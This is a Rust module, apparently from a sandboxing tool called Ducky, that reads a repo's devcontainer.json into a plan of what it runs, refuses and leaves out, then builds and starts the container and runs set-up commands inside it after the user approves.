//! Opens a repo by its devcontainer file.
//!
//! [`parse`] reads `devcontainer.json` (comments and trailing commas allowed) into a [`Plan`]:
//! what Ducky does, what it refuses (`refused`) and what it leaves out (`left_out`), each named
//! with its reason. Nothing runs before the person's one yes: `plan` answers a token over the
//! config, its Dockerfile and its Compose file, and `open` takes only that token, so a file
//! changed since is shown again.
//!
//! The container is a saved one (`containers::create`), an image comes from the chat's own
//! build (`builds::image_build`), a Compose file goes through `stacks::stack_up`: the same
//! checks as everything else in a sandbox. The repo's commands run inside the container only;
//! `initializeCommand`, which runs on the PC, never does.
#![allow(clippy::disallowed_methods)] // the file reads and engine calls run inside spawn_blocking

use std::collections::BTreeMap;
use std::path::{Path, PathBuf};
use std::sync::{Arc, OnceLock};
use std::time::Duration;

use serde_json::{json, Map, Value};
use sha2::{Digest, Sha256};

use super::containers::{self, Data, Port, Ports, Spec};
use super::panel::{refusal, unsupported};
use super::tools::agent_reads;
use super::vm::{stacks, Engine, Generation, JobSpec, OperationKey, OwnerKey};
use super::{builds, paths};
use crate::api::Api;

type Fields = Map<String, Value>;

const MAX_FILE: u64 = 256 * 1024;
const STEP_TIMEOUT: Duration = Duration::from_secs(60 * 60);
const QUICK: Duration = Duration::from_secs(120);
/// The memory a dev container gets when its file asks for none (at most the containers budget).
const MEMORY_MB: u64 = 2048;
/// Keeps a container up whose image would end at once, as the devcontainer tools do.
const KEEP_UP: &str = "while sleep 1000; do :; done";

/// Something of the file Ducky doesn't do, and why.
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct Named {
    pub what: String,
    pub why: String,
}

#[derive(Clone, Debug, PartialEq, Eq)]
pub enum Source {
    Image(String),
    /// Paths from the sandbox folder.
    Build { dockerfile: String, context: String, args: BTreeMap<String, String>, target: String },
    Compose { file: String, service: String },
}

/// One set-up command: a shell line, or a program with its words.
#[derive(Clone, Debug, PartialEq, Eq)]
pub enum Command {
    Line(String),
    Words(Vec<String>),
}

#[derive(Clone, Debug, PartialEq, Eq)]
pub struct Step {
    /// The key it came from (`postCreateCommand`), with its own name when it has one.
    pub name: String,
    pub run: Command,
    /// Once per container; the others run at every open.
    pub once: bool,
}

#[derive(Clone, Debug, PartialEq, Eq)]
pub struct Feature {
    pub name: &'static str,
    pub note: Option<String>,
}

#[derive(Clone, Debug, PartialEq, Eq)]
pub struct Plan {
    pub title: String,
    /// The container's (or the stack's) name.
    pub name: String,
    /// The repo's folder from the sandbox folder (`work/shop`).
    pub folder: String,
    pub source: Source,
    pub workspace: String,
    pub ports: Vec<u16>,
    pub env: BTreeMap<String, String>,
    pub remote_env: BTreeMap<String, String>,
    pub user: String,
    pub data: Vec<Data>,
    pub memory_mb: u64,
    pub keep_up: bool,
    pub steps: Vec<Step>,
    pub features: Vec<Feature>,
    pub refused: Vec<Named>,
    pub left_out: Vec<Named>,
}

/// Where a config stands: the repo's folder and the config's own folder, from the sandbox folder.
#[derive(Clone, Debug)]
pub struct Place {
    pub folder: String,
    pub config_dir: String,
}

// ---------------------------------------------------------------- reading

/// JSON with comments and trailing commas as plain JSON; text inside strings is untouched.
fn plain_json(text: &str) -> String {
    let mut out = String::with_capacity(text.len());
    let mut chars = text.trim_start_matches('\u{feff}').chars().peekable();
    let (mut quoted, mut escaped) = (false, false);
    while let Some(c) = chars.next() {
        if quoted {
            out.push(c);
            quoted = escaped || c != '"';
            escaped = !escaped && c == '\\';
            continue;
        }
        match (c, chars.peek()) {
            ('"', _) => {
                quoted = true;
                out.push(c);
            }
            ('/', Some('/')) => {
                while chars.peek().is_some_and(|c| *c != '\n') {
                    chars.next();
                }
            }
            ('/', Some('*')) => {
                chars.next();
                let mut last = ' ';
                for c in chars.by_ref() {
                    if last == '*' && c == '/' {
                        break;
                    }
                    last = c;
                }
                out.push(' ');
            }
            ('}' | ']', _) => {
                let end = out.trim_end().len();
                if out[..end].ends_with(',') {
                    out.truncate(end - 1);
                }
                out.push(c);
            }
            _ => out.push(c),
        }
    }
    out
}

/// `given` from the folder `base`, both relative to the sandbox folder, without leaving `inside`.
fn join_inside(base: &str, given: &str, inside: &str) -> Result<String, String> {
    let given = given.replace('\\', "/");
    let out_of = || format!("'{given}' leads out of the repo's folder.");
    if given.starts_with('/') || given.contains(':') {
        return Err(out_of());
    }
    let mut parts: Vec<&str> = base.split('/').filter(|p| !p.is_empty()).collect();
    for part in given.split('/') {
        match part {
            "" | "." => {}
            ".." => {
                parts.pop().ok_or_else(out_of)?;
            }
            name => parts.push(name),
        }
    }
    let path = parts.join("/");
    if path == inside || path.starts_with(&format!("{inside}/")) { Ok(path) } else { Err(out_of()) }
}

/// Lowercase letters, digits and single dashes, at most `max` long.
fn slug(text: &str, max: usize) -> String {
    let mut out = String::new();
    for c in text.chars().map(|c| c.to_ascii_lowercase()) {
        if c.is_ascii_alphanumeric() {
            out.push(c);
        } else if !out.is_empty() && !out.ends_with('-') {
            out.push('-');
        }
    }
    out.truncate(max);
    let out = out.trim_end_matches('-');
    if out.is_empty() { "repo".into() } else { out.into() }
}

struct Reader<'a> {
    place: &'a Place,
    workspace: String,
    refused: Vec<Named>,
    left_out: Vec<Named>,
}

impl Reader<'_> {
    fn refuse(&mut self, what: impl Into<String>, why: &str) {
        self.refused.push(Named { what: what.into(), why: why.into() });
    }

    fn leave(&mut self, what: impl Into<String>, why: &str) {
        let named = Named { what: what.into(), why: why.into() };
        if !self.left_out.contains(&named) {
            self.left_out.push(named);
        }
    }

    /// The file's `${…}` words. A variable of the PC is never read: its default, else empty.
    /// `${containerEnv:X}` stays for the shell in the container ([`exports`]).
    fn fill(&mut self, text: &str) -> String {
        let mut out = String::new();
        let mut rest = text;
        while let Some(at) = rest.find("${") {
            out.push_str(&rest[..at]);
            let Some(end) = rest[at..].find('}') else {
                break;
            };
            let word = &rest[at + 2..at + end];
            let base = self.place.folder.rsplit('/').next().unwrap_or_default().to_string();
            let mut parts = word.splitn(3, ':');
            match (parts.next().unwrap_or_default(), parts.next(), parts.next()) {
                ("localWorkspaceFolderBasename" | "containerWorkspaceFolderBasename", _, _) => out.push_str(&base),
                ("containerWorkspaceFolder" | "localWorkspaceFolder", _, _) => out.push_str(&self.workspace.clone()),
                ("devcontainerId", _, _) => out.push_str(&slug(&self.place.folder, 40)),
                ("localEnv" | "env", Some(name), default) => {
                    self.leave(format!("${{localEnv:{name}}}"), "Variables of your PC are not given to a repo; its default is used, else it is empty.");
                    out.push_str(default.unwrap_or_default());
                }
                _ => out.push_str(&rest[at..=at + end]),
            }
            rest = &rest[at + end + 1..];
        }
        out.push_str(rest);
        out
    }

    fn text(&mut self, value: &Value) -> String {
        value.as_str().map(|s| self.fill(s)).unwrap_or_default()
    }

    fn map(&mut self, value: &Value) -> BTreeMap<String, String> {
        let Some(map) = value.as_object() else { return BTreeMap::new() };
        let mut out = BTreeMap::new();
        for (name, value) in map {
            let good = !name.is_empty() && !name.starts_with(|c: char| c.is_ascii_digit()) && name.chars().all(|c| c.is_ascii_alphanumeric() || c == '_');
            match value {
                _ if !good => self.leave(name.clone(), "It is not a name a variable can have."),
                Value::Null => {}
                Value::String(s) => drop(out.insert(name.clone(), self.fill(s))),
                other => drop(out.insert(name.clone(), other.to_string())),
            }
        }
        out
    }

    fn command(&mut self, value: &Value) -> Option<Command> {
        match value {
            Value::String(line) if !line.trim().is_empty() => Some(Command::Line(self.fill(line))),
            Value::Array(words) => {
                let words: Vec<String> = words.iter().map(|w| self.text(w)).collect();
                (!words.is_empty() && !words[0].is_empty()).then_some(Command::Words(words))
            }
            _ => None,
        }
    }

    fn steps(&mut self, config: &Value) -> Vec<Step> {
        let mut out = Vec::new();
        for (key, once) in [("onCreateCommand", true), ("updateContentCommand", true), ("postCreateCommand", true), ("postStartCommand", false)] {
            // An object names several commands; the devcontainer tools run them side by side, here one after another.
            let named: Vec<(String, Value)> = match &config[key] {
                Value::Object(map) => map.iter().map(|(name, value)| (format!("{key} ({name})"), value.clone())).collect(),
                other => vec![(key.to_string(), other.clone())],
            };
            for (name, value) in named {
                if let Some(run) = self.command(&value) {
                    out.push(Step { name, run, once });
                }
            }
        }
        if !config["initializeCommand"].is_null() {
            self.refuse("initializeCommand", "It runs on your PC, outside the container.");
        }
        if !config["postAttachCommand"].is_null() {
            self.leave("postAttachCommand", "It runs when an editor attaches; run it in the terminal yourself.");
        }
        out
    }

    fn mounts(&mut self, config: &Value) -> Vec<Data> {
        let mut out: Vec<Data> = Vec::new();
        for mount in config["mounts"].as_array().into_iter().flatten() {
            let fields: BTreeMap<String, String> = match mount {
                Value::String(line) => self.fill(line).split(',').filter_map(|part| part.split_once('=')).map(|(k, v)| (k.trim().to_string(), v.trim().to_string())).collect(),
                other => self.map(other),
            };
            let get = |names: &[&str]| names.iter().find_map(|n| fields.get(*n)).cloned().unwrap_or_default();
            let (source, target) = (get(&["source", "src"]), get(&["target", "destination", "dst"]));
            if get(&["type"]) == "volume" && target.starts_with('/') && target != "/" {
                out.push(Data { name: slug(if source.is_empty() { &target } else { &source }, 40), target });
            } else {
                self.refuse(format!("mount {source} at {target}"), "A folder of your PC is never mounted into a repo's container.");
            }
        }
        out
    }

    fn features(&mut self, config: &Value) -> Vec<Feature> {
        let mut out = Vec::new();
        for (id, options) in config["features"].as_object().into_iter().flatten() {
            let bare = id.rsplit_once('@').map_or(id.as_str(), |(before, _)| before);
            let (path, last) = bare.rsplit_once('/').unwrap_or(("", bare));
            let name = last.split(':').next().unwrap_or_default();
            let known = FEATURES.iter().find(|f| f.name == name).filter(|_| path.is_empty() || path == "ghcr.io/devcontainers/features");
            if name.starts_with("docker-") {
                self.refuse(id.clone(), "It needs a privileged container or the engine's own address.");
            } else if let Some(known) = known {
                let version = options["version"].as_str().or(options.as_str()).unwrap_or_default();
                let own = matches!(version, "" | "latest" | "lts" | "os-provided");
                out.push(Feature { name: known.name, note: (!own).then(|| format!("The system's own version is installed, not {version}.")) });
            } else {
                self.leave(id.clone(), "Ducky doesn't know this feature; install it with a set-up command.");
            }
        }
        out
    }

    /// Keys that would open the container's walls, each named.
    fn walls(&mut self, config: &Value) {
        if config["privileged"] == true {
            self.refuse("privileged", "It would give the repo the whole VM.");
        }
        for (key, why) in [("capAdd", "Added rights are never given."), ("securityOpt", "The container's protection stays on."), ("runArgs", "Engine options are not taken from a repo.")] {
            for word in config[key].as_array().into_iter().flatten().filter_map(Value::as_str) {
                self.refuse(format!("{key}: {word}"), why);
            }
        }
        if !config["workspaceMount"].is_null() {
            self.leave("workspaceMount", "The repo's folder in the sandbox is mounted instead.");
        }
        if config["hostRequirements"]["gpu"] != Value::Null && config["hostRequirements"]["gpu"] != false {
            self.leave("hostRequirements.gpu", "GPU use is a switch of its own on the Settings page.");
        }
    }

    fn editor(&mut self, config: &Value) {
        let extensions = [&config["customizations"]["vscode"]["extensions"], &config["extensions"]];
        let names: Vec<&str> = extensions.iter().filter_map(|v| v.as_array()).flatten().filter_map(Value::as_str).collect();
        if !names.is_empty() {
            self.leave(format!("extensions: {}", names.join(", ")), "Install them in your own editor.");
        }
        if config["customizations"]["vscode"]["settings"].as_object().is_some_and(|s| !s.is_empty()) {
            self.leave("editor settings", "Your own editor's settings stay as they are.");
        }
    }
}

/// `8gb`, `512mb` or a number of bytes, in MB.
fn memory_mb(value: &Value) -> Option<u64> {
    let text = value.as_str()?.trim().to_ascii_lowercase();
    let digits = text.trim_end_matches(|c: char| c.is_ascii_alphabetic());
    let number: u64 = digits.trim().parse().ok()?;
    match &text[digits.len()..] {
        "tb" => number.checked_mul(1024 * 1024),
        "gb" => number.checked_mul(1024),
        "mb" => Some(number),
        "kb" => Some(number / 1024),
        _ => Some(number / (1024 * 1024)),
    }
}

/// A forwarded port as a number: `3000`, `"3000"`, `"3000:3000"`. `db:5432` is another service's.
fn port_of(value: &Value) -> Option<u16> {
    let text = value.as_u64().map(|n| n.to_string()).or_else(|| value.as_str().map(String::from))?;
    text.split(':').map(|part| part.parse::<u16>().ok().filter(|p| *p > 0)).collect::<Option<Vec<_>>>()?.last().copied()
}

/// The file as a plan. Err: it can't be opened at all, in words for the person.
pub fn parse(text: &str, place: &Place) -> Result<Plan, String> {
    let config: Value = serde_json::from_str(&plain_json(text)).map_err(|e| format!("The devcontainer file can't be read: {e}"))?;
    if !config.is_object() {
        return Err("The devcontainer file holds no settings.".into());
    }
    let base = place.folder.rsplit('/').next().unwrap_or("repo").to_string();
    let compose = config.get("dockerComposeFile").filter(|v| !v.is_null());
    let mut r = Reader { place, workspace: if compose.is_some() { "/".into() } else { format!("/workspaces/{base}") }, refused: Vec::new(), left_out: Vec::new() };
    if let Some(folder) = config["workspaceFolder"].as_str() {
        let folder = r.fill(folder);
        if !folder.starts_with('/') || folder.contains(':') || folder.split('/').any(|p| p == "..") || (folder == "/" && compose.is_none()) {
            return Err(format!("workspaceFolder must be a full path in the container: {folder}"));
        }
        r.workspace = folder;
    }

    let build = &config["build"];
    let dockerfile = [&build["dockerfile"], &build["dockerFile"], &config["dockerFile"]].into_iter().find_map(Value::as_str);
    let source = if let Some(files) = compose {
        let files: Vec<String> = files.as_array().map_or_else(|| vec![files.clone()], Clone::clone).iter().map(|f| r.text(f)).collect();
        let first = files.first().filter(|f| !f.is_empty()).ok_or("dockerComposeFile names no file.")?;
        for more in &files[1..] {
            r.leave(format!("Compose file {more}"), "Only the first Compose file is read; put its settings there.");
        }
        let service = config["service"].as_str().filter(|s| !s.is_empty()).ok_or("A devcontainer file with a Compose file needs `service`.")?;
        if config["runServices"].is_array() {
            r.leave("runServices", "Every service of the Compose file is started.");
        }
        Source::Compose { file: join_inside(&place.config_dir, first, &place.folder)?, service: service.into() }
    } else if let Some(file) = dockerfile {
        let context = build["context"].as_str().or(config["context"].as_str()).unwrap_or(".");
        if !build["cacheFrom"].is_null() {
            r.leave("build.cacheFrom", "The build uses the sandbox's own cache.");
        }
        if build["options"].as_array().is_some_and(|o| !o.is_empty()) {
            r.refuse("build.options", "Engine options are not taken from a repo.");
        }
        Source::Build {
            dockerfile: join_inside(&place.config_dir, file, &place.folder)?,
            context: join_inside(&place.config_dir, context, &place.folder)?,
            args: r.map(&build["args"]),
            target: build["target"].as_str().unwrap_or_default().into(),
        }
    } else {
        let image = r.text(&config["image"]);
        if image.is_empty() {
            return Err("The devcontainer file names no image, no Dockerfile and no Compose file.".into());
        }
        Source::Image(image)
    };

    let mut ports = Vec::new();
    let app = &config["appPort"];
    let app = app.as_array().cloned().unwrap_or_else(|| if app.is_null() { Vec::new() } else { vec![app.clone()] });
    for value in config["forwardPorts"].as_array().cloned().unwrap_or_default().iter().chain(&app) {
        match port_of(value) {
            Some(port) if ports.contains(&port) => {}
            Some(port) if ports.len() < 20 => ports.push(port),
            _ => r.leave(format!("port {}", value.to_string().trim_matches('"')), "Only ports of this container are opened, at most 20."),
        }
    }
    if compose.is_some() && !ports.is_empty() {
        r.leave("forwardPorts", "With a Compose file, its own `ports` are opened.");
        ports.clear();
    }

    r.walls(&config);
    r.editor(&config);
    let data = r.mounts(&config);
    let env = r.map(&config["containerEnv"]);
    let remote_env = r.map(&config["remoteEnv"]);
    let steps = r.steps(&config);
    let features = r.features(&config);
    if compose.is_some() && !data.is_empty() {
        r.leave("mounts", "With a Compose file, its own volumes are used.");
    }
    let user = [&config["remoteUser"], &config["containerUser"]].into_iter().map(|u| r.text(u)).find(|u| !u.is_empty()).unwrap_or_default();
    if user.starts_with('-') || !user.chars().all(|c| c.is_ascii_alphanumeric() || "_.-:".contains(c)) {
        return Err(format!("Not a user name: {user}"));
    }
    Ok(Plan {
        title: config["name"].as_str().filter(|n| !n.trim().is_empty()).unwrap_or(&base).to_string(),
        name: format!("dev-{}", slug(&base, 26)),
        folder: place.folder.clone(),
        source,
        workspace: r.workspace.clone(),
        ports,
        // With Compose the service was made without them: they are set for every command instead.
        remote_env: if compose.is_some() { env.clone().into_iter().chain(remote_env).collect() } else { remote_env },
        env: if compose.is_some() { BTreeMap::new() } else { env },
        user,
        data: if compose.is_some() { Vec::new() } else { data },
        memory_mb: memory_mb(&config["hostRequirements"]["memory"]).unwrap_or(MEMORY_MB),
        keep_up: config["overrideCommand"] != false,
        steps,
        features,
        refused: r.refused,
        left_out: r.left_out,
    })
}

// ---------------------------------------------------------------- features

struct Known {
    name: &'static str,
    /// What says it is there already.
    program: &'static str,
    apt: &'static str,
    apk: &'static str,
    dnf: &'static str,
}

/// The most used features, from the image's own package manager. The published ones run a
/// script from the internet as root; these don't.
const FEATURES: &[Known] = &[
    Known { name: "common-utils", program: "jq", apt: "ca-certificates curl wget git less procps unzip zip jq nano", apk: "ca-certificates bash curl wget git less procps unzip zip jq nano", dnf: "ca-certificates curl wget git less procps-ng unzip zip jq nano" },
    Known { name: "git", program: "git", apt: "git ca-certificates", apk: "git", dnf: "git" },
    Known { name: "git-lfs", program: "git-lfs", apt: "git-lfs", apk: "git-lfs", dnf: "git-lfs" },
    Known { name: "github-cli", program: "gh", apt: "gh", apk: "github-cli", dnf: "gh" },
    Known { name: "node", program: "node", apt: "nodejs npm", apk: "nodejs npm", dnf: "nodejs npm" },
    Known { name: "python", program: "python3", apt: "python3 python3-pip python3-venv", apk: "python3 py3-pip", dnf: "python3 python3-pip" },
    Known { name: "go", program: "go", apt: "golang-go", apk: "go", dnf: "golang" },
    Known { name: "java", program: "java", apt: "default-jdk-headless", apk: "openjdk17-jdk", dnf: "java-17-openjdk-devel" },
    Known { name: "rust", program: "cargo", apt: "rustc cargo", apk: "rust cargo", dnf: "rust cargo" },
    Known { name: "ruby", program: "ruby", apt: "ruby-full", apk: "ruby ruby-dev", dnf: "ruby" },
    Known { name: "php", program: "php", apt: "php-cli", apk: "php", dnf: "php-cli" },
];

/// The script that installs `name` as root; it does nothing when the program is there.
fn feature_script(name: &str) -> Option<String> {
    let f = FEATURES.iter().find(|f| f.name == name)?;
    Some(format!(
        "command -v {program} >/dev/null 2>&1 && exit 0\n\
         if command -v apt-get >/dev/null 2>&1; then export DEBIAN_FRONTEND=noninteractive; apt-get update && apt-get install -y --no-install-recommends {apt}\n\
         elif command -v apk >/dev/null 2>&1; then apk add --no-cache {apk}\n\
         elif command -v dnf >/dev/null 2>&1; then dnf install -y {dnf}\n\
         else echo 'This image has no package manager Ducky knows.' >&2; exit 1; fi",
        program = f.program,
        apt = f.apt,
        apk = f.apk,
        dnf = f.dnf,
    ))
}

// ---------------------------------------------------------------- the Dockerfile

/// The Dockerfile with the file's build arguments as each `ARG`'s default, cut after `target`.
// ponytail: `image_build` takes both itself now; this one file also carries what the features add.
fn dockerfile_for(text: &str, args: &BTreeMap<String, String>, target: &str) -> Result<String, String> {
    let word = |line: &str, n: usize| line.split_whitespace().nth(n).unwrap_or_default().to_string();
    let mut out = String::new();
    let mut in_target = false;
    for line in text.lines() {
        let first = word(line, 0).to_ascii_uppercase();
        if first == "FROM" {
            if in_target {
                return Ok(out);
            }
            let words: Vec<&str> = line.split_whitespace().collect();
            in_target = !target.is_empty() && words.windows(2).any(|w| w[0].eq_ignore_ascii_case("as") && w[1].eq_ignore_ascii_case(target));
        }
        let name = word(line, 1).split('=').next().unwrap_or_default().to_string();
        match args.get(&name).filter(|_| first == "ARG") {
            Some(value) if value.contains(['\n', '\r']) => return Err(format!("The build argument {name} has a line break.")),
            Some(value) => out.push_str(&format!("ARG {name}=\"{}\"\n", value.replace('\\', "\\\\").replace('"', "\\\"").replace('$', "\\$"))),
            None => {
                out.push_str(line);
                out.push('\n');
            }
        }
    }
    if target.is_empty() || in_target { Ok(out) } else { Err(format!("The Dockerfile has no stage named {target}.")) }
}

// ---------------------------------------------------------------- commands in the container

fn quoted(text: &str) -> String {
    format!("'{}'", text.replace('\'', r"'\''"))
}

/// `export NAME=…;` for each value; `${containerEnv:X}` is the container's own `$X`.
fn exports(env: &BTreeMap<String, String>) -> String {
    let mut out = String::new();
    for (name, value) in env {
        let mut set = String::new();
        let mut rest = value.as_str();
        while let Some((before, after)) = rest.split_once("${containerEnv:") {
            let Some((word, tail)) = after.split_once('}') else { break };
            set.push_str(&quoted(before));
            let var = word.split(':').next().unwrap_or_default();
            if !var.is_empty() && !var.starts_with(|c: char| c.is_ascii_digit()) && var.chars().all(|c| c.is_ascii_alphanumeric() || c == '_') {
                set.push_str(&format!("\"${{{var}-}}\""));
            }
            rest = tail;
        }
        set.push_str(&quoted(rest));
        out.push_str(&format!("export {name}={set}; "));
    }
    out
}

/// `podman exec` for `run` in `container`, as `user` in `dir`.
fn exec_args(container: &str, user: &str, dir: &str, env: &BTreeMap<String, String>, run: &Command) -> Vec<String> {
    let mut out: Vec<String> = vec!["exec".into()];
    if !user.is_empty() {
        out.extend(["-u".to_string(), user.into()]);
    }
    out.extend(["-w".to_string(), dir.into(), container.into(), "sh".into(), "-c".into()]);
    match run {
        Command::Line(line) => out.push(format!("{}{line}", exports(env))),
        Command::Words(words) => {
            out.push(format!("{}exec \"$@\"", exports(env)));
            out.push("sh".into());
            out.extend(words.iter().cloned());
        }
    }
    out
}

fn podman(engine: &dyn Engine, owner: &OwnerKey, args: Vec<String>, timeout: Duration) -> Result<(i32, String), String> {
    let spec = JobSpec { program: "podman".into(), args, cwd: None, env: Vec::new(), timeout };
    let out = engine.run(&OperationKey(format!("devcontainer-{}", crate::api::uuid4())), owner, &spec).map_err(|e| e.to_string())?;
    let mut text = String::from_utf8_lossy(&out.stdout).into_owned();
    text.push_str(&String::from_utf8_lossy(&out.stderr));
    Ok((out.exit_code, text))
}

fn tail(text: &str) -> String {
    let text = text.trim();
    let skip = text.chars().count().saturating_sub(1500);
    text.chars().skip(skip).collect()
}

/// The user the image itself names for this (`devcontainer.metadata`, the images of the
/// devcontainers project carry it); "" when it names none.
fn image_user(label: &str) -> String {
    let rows: Value = serde_json::from_str(label.trim()).unwrap_or_default();
    let rows = rows.as_array().cloned().unwrap_or_else(|| vec![rows]);
    let user = rows.iter().rev().find_map(|row| row["remoteUser"].as_str().or(row["containerUser"].as_str())).unwrap_or_default();
    if user.chars().all(|c| c.is_ascii_alphanumeric() || "_-".contains(c)) && !user.starts_with('-') { user.into() } else { String::new() }
}

/// Features, then the commands: those of the set-up once per container (a mark in it says they
/// ran), `postStartCommand` every time. The first one that fails ends it, as in the devcontainer tools.
fn set_up(engine: &dyn Engine, owner: &OwnerKey, plan: &Plan, container: &str, say: &dyn Fn(&str)) -> Result<(), String> {
    const MARK: &str = "/var/tmp/.ducky-devcontainer-ready";
    let none = BTreeMap::new();
    let root = |line: &str| exec_args(container, "0", "/", &none, &Command::Line(line.into()));
    let done = podman(engine, owner, root(&format!("test -e {MARK}")), QUICK)?.0 == 0;
    let user = if plan.user.is_empty() {
        let label = ["container", "inspect", "--format", r#"{{index .Config.Labels "devcontainer.metadata"}}"#, container].map(String::from).to_vec();
        podman(engine, owner, label, QUICK).ok().filter(|(code, _)| *code == 0).map(|(_, text)| image_user(&text)).unwrap_or_default()
    } else {
        plan.user.clone()
    };
    if !done {
        for feature in &plan.features {
            say(&format!("Installing {}", feature.name));
            let script = feature_script(feature.name).unwrap_or_default();
            let (code, text) = podman(engine, owner, root(&script), STEP_TIMEOUT)?;
            if code != 0 {
                return Err(format!("Installing {} failed (exit {code}): {}", feature.name, tail(&text)));
            }
        }
    }
    for step in plan.steps.iter().filter(|s| !(s.once && done)) {
        say(&format!("Running {}", step.name));
        let (code, text) = podman(engine, owner, exec_args(container, &user, &plan.workspace, &plan.remote_env, &step.run), STEP_TIMEOUT)?;
        if code != 0 {
            return Err(format!("{} failed (exit {code}): {}", step.name, tail(&text)));
        }
    }
    if !done {
        podman(engine, owner, root(&format!("touch {MARK}")), QUICK)?;
    }
    Ok(())
}

// ---------------------------------------------------------------- opening

/// The saved container of a plan. `first`: no container of that name yet, so a forwarded port
/// keeps its own number when it is free here; later any port counts as the same one.
fn spec_of(plan: &Plan, image: String, budget: (u64, f64), first: bool, ports: &dyn Ports) -> Spec {
    Spec {
        name: plan.name.clone(),
        image,
        command: plan.keep_up.then(|| ["/bin/sh", "-c", KEEP_UP].map(String::from).to_vec()),
        workdir: Some(plan.workspace.clone()),
        binds: vec![containers::Bind { source: plan.folder.clone(), target: plan.workspace.clone(), read_only: false }],
        data: plan.data.clone(),
        env: plan.env.clone(),
        ports: plan.ports.iter().map(|p| Port { container: *p, host: if first && *p >= 1024 && ports.free(*p) { *p } else { 0 } }).collect(),
        memory_mb: plan.memory_mb.min(budget.0),
        cpus: budget.1,
        ..Spec::default()
    }
}

/// Builds the plan's Dockerfile in the chat's sandbox; the image's full name.
fn build(chat: &str, root: &Path, plan: &Plan, engine: &dyn Engine) -> Result<String, String> {
    let Source::Build { dockerfile, context, args, target } = &plan.source else { return Err("Nothing to build.".into()) };
    let text = read(&root.join(dockerfile), chat)?;
    let file = if args.is_empty() && target.is_empty() {
        dockerfile.clone()
    } else {
        let folder = root.join("temp").join("ducky-devcontainer");
        std::fs::create_dir_all(&folder).map_err(|e| e.to_string())?;
        let file = folder.join(format!("{}.Dockerfile", plan.name));
        if !paths::is_sandbox_path(&file, chat) {
            return Err("The sandbox's temp folder leads out of it.".into());
        }
        std::fs::write(&file, dockerfile_for(&text, args, target)?).map_err(|e| e.to_string())?;
        format!("temp/ducky-devcontainer/{}.Dockerfile", plan.name)
    };
    let owner = OwnerKey::new(chat, chat);
    let to_box = |p: &Path| super::vm::paths::client_path(&p.to_string_lossy());
    let bases = |bases: &[String]| {
        super::tools::bases_ok(bases)?;
        engine.wake().map_err(|e| e.to_string())?;
        builds::fetch_bases(super::registry::shared(), &owner, bases, &builds::history(chat))
    };
    let asked = json!({"context": context, "dockerfile": file, "tag": format!("{}:current", plan.name)});
    let built = builds::image_build(Some(engine), &owner, chat, &asked, &to_box, &bases)?;
    let image = built["image"].as_str().unwrap_or_default();
    super::inventory::image_ran_by(image, chat);
    containers::run_name(&owner, image, &builds::history(chat))
}

/// Everything after the yes. Blocking; the last word is what the job says it did.
fn open_now(chat: &str, project: &str, plan: &Plan, say: &dyn Fn(&str)) -> Result<String, String> {
    let root = paths::sandbox_dir(chat, false)?;
    let engine = super::vm::production_for(chat).ok_or(containers::NO_ENGINE)?;
    let engine = engine.as_ref();
    say("Waking the sandbox VM");
    engine.wake().map_err(|e| e.to_string())?;
    let _up = engine.hold();
    let owner = OwnerKey::new(chat, chat);
    let container = match &plan.source {
        Source::Compose { file, service } => {
            say("Checking the Compose file");
            let me = agent_reads::Caller { chat: chat.into(), project: project.into() };
            let up = |revision: &str| super::tools::stack_call(&me, &root, true, |ctx| stacks::stack_up(ctx, file, &plan.name, revision));
            let fail = |out: &Value| format!("The Compose file was not started: {}", out["error"].as_str().unwrap_or("no reason given"));
            let checked = up("");
            let revision = checked["revision"].as_str().filter(|_| checked["ok"] == true).ok_or_else(|| fail(&checked))?;
            say("Starting its services");
            let started = up(revision);
            if started["ok"] != true {
                return Err(fail(&started));
            }
            let listed = started["services"].as_array().into_iter().flatten().find(|s| s["Service"] == service.as_str()).and_then(|s| s["Name"].as_str());
            listed.map_or_else(|| format!("{}-{service}-1", stacks::project_name(chat, &plan.name)), String::from)
        }
        source => {
            let image = match source {
                Source::Image(image) => image.clone(),
                _ => {
                    say("Building the image");
                    build(chat, &root, plan, engine)?
                }
            };
            say("Making the container");
            let room = super::resource_control::budgets().containers;
            containers::with_live(chat, chat, &root, |ctx| {
                let first = ctx.saved.get(chat, &plan.name).is_none();
                let spec = spec_of(plan, image, (room.memory_mb, f64::from(room.cpus)), first, ctx.ports);
                let made = if first { containers::create(ctx, &spec) } else { containers::replace(ctx, &spec) };
                let ran = made.and_then(|_| containers::start(ctx, &plan.name));
                let answer = containers::saved_reply(&plan.name, ran);
                if answer["ok"] != true {
                    return Err(answer["error"].as_str().unwrap_or("The container was not started.").to_string());
                }
                let record = ctx.saved.get(chat, &plan.name).ok_or("The container's record is gone.")?;
                for port in &record.spec.ports {
                    say(&format!("Port {} is at 127.0.0.1:{}", port.container, port.host));
                }
                Ok(record.container)
            })??
        }
    };
    super::inventory::services_changed();
    set_up(engine, &owner, plan, &container, say)?;
    Ok(format!("Open: {} in {container}", plan.workspace))
}

// ---------------------------------------------------------------- the files

/// A small text file of this chat's sandbox (links are followed and must stay in it).
fn read(path: &Path, chat: &str) -> Result<String, String> {
    if !paths::is_sandbox_path(path, chat) {
        return Err(format!("{} is outside this chat's sandbox.", path.display()));
    }
    let meta = std::fs::metadata(path).map_err(|_| format!("No file at {}.", path.display()))?;
    if !meta.is_file() || meta.len() > MAX_FILE {
        return Err(format!("{} is not a file of at most 256 KB.", path.display()));
    }
    std::fs::read_to_string(path).map_err(|e| format!("{}: {e}", path.display()))
}

/// The devcontainer files of the repo at `folder`, in the order the format looks for them.
fn configs_in(repo: &Path) -> Vec<String> {
    let mut out: Vec<String> = [".devcontainer/devcontainer.json", ".devcontainer.json"].into_iter().filter(|f| repo.join(f).is_file()).map(String::from).collect();
    let mut more: Vec<String> = std::fs::read_dir(repo.join(".devcontainer"))
        .into_iter()
        .flatten()
        .flatten()
        .map(|e| format!(".devcontainer/{}/devcontainer.json", e.file_name().to_string_lossy()))
        .filter(|f| repo.join(f).is_file())
        .collect();
    more.sort();
    out.extend(more);
    out
}

/// The repos in `work` with a devcontainer file.
fn find(root: &Path) -> Vec<Value> {
    let work = root.join("work");
    let mut folders: Vec<(String, PathBuf)> = vec![("work".into(), work.clone())];
    // ponytail: the first level of `work` (where a clone lands); a deeper repo is named by its folder.
    let below = std::fs::read_dir(&work).into_iter().flatten().flatten().filter(|e| e.file_type().is_ok_and(|t| t.is_dir()));
    folders.extend(below.map(|e| (format!("work/{}", e.file_name().to_string_lossy()), e.path())));
    folders.sort();
